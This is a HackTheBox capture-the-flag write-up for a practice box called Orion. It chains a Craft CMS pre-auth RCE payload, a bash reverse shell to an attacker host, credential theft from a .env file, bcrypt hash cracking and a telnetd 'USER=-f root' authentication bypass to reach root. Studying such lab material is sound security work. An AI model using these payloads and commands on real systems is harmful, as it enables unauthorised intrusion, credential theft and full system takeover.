# Orion — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20RCE%20%7C%20CMS%20%7C%20Credential%20Reuse-red)
![Status](https://img.shields.io/badge/Status-Complete-brightgreen)

---

## Overview

Orion is an easy-difficulty Linux box simulating a telecom company running **Craft CMS 5.6.16** on nginx. The initial foothold is a pre-auth RCE in Craft's image-transform endpoint (**CVE-2025-32432**), followed by credential discovery in a `.env` file, MySQL access, a cracked bcrypt hash, and SSH as a local user. The final step is a textbook authentication bypass in a legacy **telnetd** build (**CVE-2026-24061**) to land on root.

```
Craft CMS 5.6.16 → CVE-2025-32432 (pre-auth RCE via CSRF-bypass + Yii object injection)
  └─► shell as www-data
        └─► .env file leaks MySQL credentials
              └─► MySQL dump → bcrypt hash → cracked (rockyou.txt)
                    └─► credential reuse → SSH as adam → user flag
                          └─► localhost telnetd (GNU Inetutils 2.7)
                                └─► CVE-2026-24061 → USER="-f root" → root flag
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="orion.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
nmap -sCV -p- -T4 "$TARGET_IP"
```

Two ports are open:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://orion.htb/
```

- **SSH** on 22
- **HTTP** on 80, redirecting to `http://orion.htb/`

The redirect leaks the hostname. Add it:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

---

## 2. Web Enumeration

Browsing `http://orion.htb/` reveals a telecom company landing page with **"Powered by CraftCMS"** in the footer. Directory fuzzing confirms `/admin` → `/admin/login`, and the login page leaks the exact version: **Craft CMS 5.6.16**.

That version is vulnerable to **CVE-2025-32432** — an unauthenticated RCE in Craft's image transform endpoint, caused by Yii's object-configuration system trusting attacker-controlled JSON to decide which PHP class gets instantiated.

---

## 3. Initial Access — CVE-2025-32432

### 3.1 — Manual CSRF Bypass

The `actions/assets/generate-transform` endpoint is **CSRF-protected**, but Craft/Yii ties CSRF validation to session state. To exploit it manually you need three things from the **same session**:

- `CraftSessionId` cookie
- `CRAFT_CSRF_TOKEN` cookie (Yii's server-side reference)
- the actual `csrfTokenValue`, embedded in the login page's HTML/JS

Grab them:

```bash
curl -s -c cookies.txt http://$HOST/admin/login -o login.html
grep -o 'csrfTokenValue[^,]*' login.html
cat cookies.txt
```

### 3.2 — The Payload

Using `GuzzleHttp\Psr7\FnStream` with `_fn_close: phpinfo`, its destructor calls `phpinfo()` when the object is torn down — confirming arbitrary function execution:

```json
{
  "assetId": 1,
  "handle": {
    "width": 123,
    "height": 123,
    "as session": {
      "class": "craft\\behaviors\\FieldLayoutBehavior",
      "__class": "GuzzleHttp\\Psr7\\FnStream",
      "__construct()": [[]],
      "_fn_close": "phpinfo"
    }
  }
}
```

Send it with the CSRF token and session cookies:

```bash
curl -s -b cookies.txt \
  -H "X-CSRF-Token: <csrfTokenValue>" \
  -H "Content-Type: application/json" \
  -X POST \
  "http://$HOST/index.php?p=actions/assets/generate-transform" \
  -d @payload.json -o response.html -w "HTTP %{http_code}\n"

grep -i "PHP Version" response.html
```

```text
PHP Version 8.2.30
```

**CSRF bypassed, arbitrary function execution confirmed.**

### 3.3 — Reverse Shell

Replace `phpinfo` with a command execution function (e.g. `system`) or use a public PoC that handles the session-poisoning step reliably:

```bash
git clone https://github.com/P34NUT2/CVE-2025-32432-exploit-by-P34NUT
cd CVE-2025-32432-exploit-by-P34NUT
```

Start a listener:

```bash
nc -nvlp "$LPORT"
```

Run the exploit:

```bash
python3 craftcms_rce_exploit_php.py -u "http://$HOST" -c "bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'"
```

> Many public PoCs fail against real targets due to URL parameter encoding, broken handling of special characters (`&`, `>`, `<`), or PHP session file truncation. The P34NUT exploit uses Base64 wrapper pipelines to achieve reliable execution.

Stabilize the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then on your own terminal:
stty raw -echo; fg
export TERM=xterm-256color
```

```text
www-data@orion:~$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 4. Post-Exploitation — Credential Discovery

### 4.1 — Environment File

Craft CMS stores its database credentials in a `.env` file at the webroot:

```bash
cat /var/www/html/.env
```

```text
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craftdb
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
CRAFT_DB_SCHEMA=
CRAFT_DB_TABLE_PREFIX=
```

### 4.2 — MySQL Enumeration

Connect to the local database:

```bash
mysql -u craftuser -p'SuperSecureCraft123Pass!' -h 127.0.0.1 craftdb
```

Enumerate users:

```sql
SELECT username, email, password FROM users;
```

```text
+----------+----------------------+--------------------------------------------------------------+
| username | email                | password                                                     |
+----------+----------------------+--------------------------------------------------------------+
| admin    | admin@orion.htb      | $2y$13$...                                                   |
| adam     | adam@orion.htb       | $2y$13$...                                                   |
+----------+----------------------+--------------------------------------------------------------+
```

### 4.3 — Cracking the bcrypt Hash

The hash is **bcrypt** (`$2y$13$...`). Save it and crack with `rockyou.txt`:

```bash
echo '$2y$13$<hash>' > hash.txt
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
```

Or with John:

```bash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

The cracked password belongs to the **`adam`** user — **`darkangel`** .

---

## 5. Lateral Movement — SSH as adam

The password is reused on the local system account:

```bash
ssh adam@"$TARGET_IP"
```

> Password reuse confirmed ✅

---

## 6. User Flag

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 7. Privilege Escalation — CVE-2026-24061 (Telnetd Auth Bypass)

### 7.1 — Local Enumeration

Look at listening services on localhost:

```bash
netstat -tulnp
```

```text
tcp   0   0 127.0.0.1:23    0.0.0.0:*   LISTEN   -
tcp   0   0 127.0.0.1:3306  0.0.0.0:*   LISTEN   -
```

**Port 23** — telnet — is listening on **localhost only**.

Check the client version:

```bash
telnet --version
```

```text
telnet (GNU inetutils) 2.7
```

GNU Inetutils **2.7** is vulnerable to **CVE-2026-24061** — an argument injection flaw in the telnetd daemon that lets an attacker bypass authentication entirely .

### 7.2 — How the Vulnerability Works

When a client connects, telnetd negotiates the `NEW_ENVIRON` option and forwards the client-supplied **`USER`** environment variable directly to `/usr/bin/login` — **without sanitization** .

`login` has a `-f` flag that **skips password authentication** for an already-authenticated user. If an attacker sets `USER="-f root"` and forces the client to send that environment variable with the **`-a`** (`--login`) flag, the daemon invokes:

```text
/usr/bin/login -f root
```

which drops straight into a **root shell** with no password prompt .

- **Affected:** GNU Inetutils telnetd ≤ 2.7
- **CWE:** CWE-88 (Argument Injection)
- **CVSS:** 9.8 (Critical)

### 7.3 — Triggering the Bypass

From the `adam` shell, set the `USER` environment variable to `-f root` and connect to the local telnet daemon using `telnet -a` :

```bash
USER="-f root" telnet -a 127.0.0.1
```

```text
Trying 127.0.0.1...
Connected to 127.0.0.1.
Escape character is '^]'.
Linux 5.15.0-177-generic (orion) (pts/2)
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-177-generic x86_64)

root@orion:~# id
uid=0(root) gid=0(root) groups=0(root)
```

> **Instant root shell** — no password, no cracking, no exploit binary. Just an environment variable and the `-a` flag .

---

## 8. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 9. Lessons Learned

- **Incomplete patches are still vulnerabilities.** Craft CMS patched its image-transform endpoint, but the underlying Yii object-injection flaw remained — and the CSRF protection could be bypassed by tying the request to a valid session.
- **`.env` files are the first thing to read.** Database credentials in plaintext gave full access to the application's backend.
- **Password reuse bridges application and system accounts.** The bcrypt hash cracked to `darkangel`, which was reused as `adam`'s SSH password.
- **Localhost-only services still matter.** Telnet was bound to `127.0.0.1` — invisible from outside, but reachable from any local shell. Local-only is not a security boundary.
- **Environment variables are attacker-controlled input.** `telnetd` forwarded `USER` straight to `login` without sanitization — and `login -f` skips authentication. One environment variable = instant root.
- **Legacy daemons in modern distros are red flags.** Ubuntu 22.04 does not ship `inetd` by default. Its presence on Orion was a deliberate misconfiguration — and a direct path to root.

---

